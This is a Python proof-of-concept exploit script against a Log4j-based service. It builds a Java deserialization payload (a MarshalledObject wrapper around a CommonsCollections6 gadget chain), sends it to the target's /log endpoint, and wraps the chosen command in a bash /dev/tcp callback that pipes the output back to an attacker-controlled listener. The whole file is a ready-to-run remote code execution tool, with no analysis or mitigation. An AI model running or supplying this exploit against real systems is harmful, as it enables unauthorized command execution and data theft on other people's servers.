#!/usr/bin/env python3
"""
Log4j FilteredObjectInputStream Bypass - RCE via MarshalledObject + CC6

Usage:
    python3 poc.py -u http://TARGET:8000 --cmd id --lhost ATTACKER_IP
"""

import argparse
import base64
import os
import socket
import subprocess
import sys
import threading
import urllib.request
import urllib.error

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
EXPLOIT_DIR = os.path.join(SCRIPT_DIR, "exploit")
EXPLOIT_CLASSES = os.path.join(EXPLOIT_DIR, "target", "classes")
EXPLOIT_LIB = os.path.join(EXPLOIT_DIR, "target", "lib")


def build_exploit():
    if os.path.isdir(EXPLOIT_CLASSES) and os.path.isdir(EXPLOIT_LIB):
        return
    print("[*] building exploit (first run) ...")
    proc = subprocess.run(
        ["mvn", "package", "-q", "-DskipTests"],
        cwd=EXPLOIT_DIR, capture_output=True,
    )
    if proc.returncode != 0:
        sys.exit("[-] maven build failed:\n" + proc.stderr.decode())
    print("[+] exploit built\n")


def generate_payload(cmd: str) -> bytes:
    build_exploit()
    classpath = EXPLOIT_CLASSES + os.pathsep + os.path.join(EXPLOIT_LIB, "*")
    proc = subprocess.run(
        ["java", "-cp", classpath, "PayloadGenerator", cmd],
        capture_output=True,
    )
    if proc.returncode != 0:
        sys.exit("[-] payload generation failed:\n" + proc.stderr.decode())

    for line in proc.stderr.decode().strip().splitlines():
        if line.startswith("[gen]"):
            print("    " + line)

    return base64.b64decode(proc.stdout.decode().strip())


def send(url: str, payload: bytes):
    req = urllib.request.Request(
        url.rstrip("/") + "/log",
        data=payload,
        headers={"Content-Type": "application/x-java-serialized-object"},
        method="POST",
    )
    try:
        r = urllib.request.urlopen(req, timeout=10)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
    except Exception as e:
        return None, str(e)


def listen(port, timeout=10):
    result = {"data": None}
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(1)
    srv.settimeout(timeout)
    try:
        conn, _ = srv.accept()
        buf = b""
        conn.settimeout(5)
        while True:
            try:
                chunk = conn.recv(4096)
                if not chunk:
                    break
                buf += chunk
            except socket.timeout:
                break
        conn.close()
        result["data"] = buf.decode().strip()
    except socket.timeout:
        pass
    finally:
        srv.close()
    return result


def main():
    ap = argparse.ArgumentParser(
        description="Log4j FOIS MarshalledObject Bypass + CC6 RCE")
    ap.add_argument("-u", "--url", required=True, help="target URL")
    ap.add_argument("--cmd", required=True, help="command to execute")
    ap.add_argument("--lhost", required=True, help="attacker IP (reachable from target)")
    ap.add_argument("--lport", type=int, default=9999, help="callback port (default: 9999)")
    args = ap.parse_args()

    print("[*] Log4j FOIS MarshalledObject Bypass + CC6 RCE")
    print(f"[*] target:  {args.url}")
    print(f"[*] command: {args.cmd}")
    print(f"[*] callback: {args.lhost}:{args.lport}\n")

    callback_cmd = (
        f"{{ {args.cmd}; }} 2>&1 | "
        f"bash -c 'exec 3<>/dev/tcp/{args.lhost}/{args.lport}; cat >&3'"
    )

    print("[*] generating payload ...")
    payload = generate_payload(callback_cmd)
    print(f"[*] payload: {len(payload)} bytes\n")

    result = {"data": None}

    def do_listen():
        r = listen(args.lport)
        result["data"] = r["data"]

    listener = threading.Thread(target=do_listen, daemon=True)
    listener.start()

    print(f"[*] listening on 0.0.0.0:{args.lport}")
    print(f"[*] POST {args.url}/log")
    status, body = send(args.url, payload)

    if status == 200:
        print(f"[+] HTTP {status} - payload deserialized")
        print(f"[+] response: {body}\n")
        listener.join(timeout=10)
        if result["data"]:
            print("[+] RCE output:\n" + result["data"])
        else:
            print("[!] no callback received (check --lhost is reachable from target)")
    elif status:
        print(f"[-] HTTP {status}: {body}")
    else:
        print(f"[-] connection failed: {body}")


if __name__ == "__main__":
    main()
